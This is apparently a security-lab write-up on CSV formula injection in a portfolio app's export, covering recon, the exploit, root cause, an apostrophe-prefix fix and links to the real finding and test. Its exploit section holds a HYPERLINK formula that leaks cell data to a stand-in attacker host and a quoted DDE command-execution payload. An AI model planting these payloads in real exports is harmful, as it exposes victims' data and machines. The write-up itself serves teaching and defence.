# 2. Audit Trail: CSV formula injection

**Class:** CWE-1236, improper neutralization of formula elements in a CSV file ·
**Endpoints:** `POST /holdings/note`, `GET /export.csv`, `POST /auditor`

## Recon

Each holding has a free-text note, and the CSV export includes it unchanged:

```bash
curl -s -b jar -d 'holding_id=1&note=hello' http://127.0.0.1:8765/holdings/note
curl -s -b jar http://127.0.0.1:8765/export.csv
# id,symbol,name,units,price,note
# 1,VTI,Vanguard Total Stock Market ETF,41.0,287.12,hello
```

CSV has no types. When a spreadsheet opens the file, any cell that starts with
`=`, `+`, `-` or `@` (and in some apps a tab or carriage return) is treated as
a formula.

## Exploit

Plant a formula in the note, then ask the auditor to open the export:

```bash
curl -s -b jar --data-urlencode 'holding_id=1' \
  --data-urlencode 'note==HYPERLINK("https://attacker.invalid/?"&A1,"Details")' \
  http://127.0.0.1:8765/holdings/note
curl -s -b jar -X POST http://127.0.0.1:8765/auditor
# The auditor's spreadsheet evaluated '=HYPERLINK(...)'. ... SSLAB{csv-…}
```

In a real spreadsheet, `HYPERLINK` can build a link out of other cells' values,
so one click sends them to the attacker. Older Excel builds also allowed DDE
payloads such as `=cmd|' /C calc'!A0`, which ran a command after the user
dismissed a warning. The attacker never touches the victim's machine directly.
The victim's own spreadsheet program does the work.

## Root cause

The server is technically correct: it writes valid CSV. The problem is that
whoever opens the file trusts it, and the export copies text that a user
controls into a cell that another user's program treats as code.

## Fix

Neutralise every cell that a spreadsheet would read as a formula by prefixing it
with an apostrophe. Spreadsheets show that cell as text:

```python
if isinstance(value, str) and value.startswith(("=", "+", "-", "@", "\t", "\r")):
    return "'" + value
```

This changes how the data looks, which is why it applies only to the export
meant for spreadsheets and not to the database.

## In the real StonkSmith

This is finding **SS-03** in the
[security assessment](../../docs/pentest-report.md#ss-03-csv-formula-injection-in-export).
`stonksmithdb export` copied scraped transaction descriptions straight into the
CSV. The fix is `inert()` in
[`helpers/db.py`](../../src/stonksmith/helpers/db.py), which uses the same
trigger list as the lab, and the test that holds it is
[`test_an_export_is_owner_only_and_inert_in_a_spreadsheet.py`](../../tests/test_an_export_is_owner_only_and_inert_in_a_spreadsheet.py).
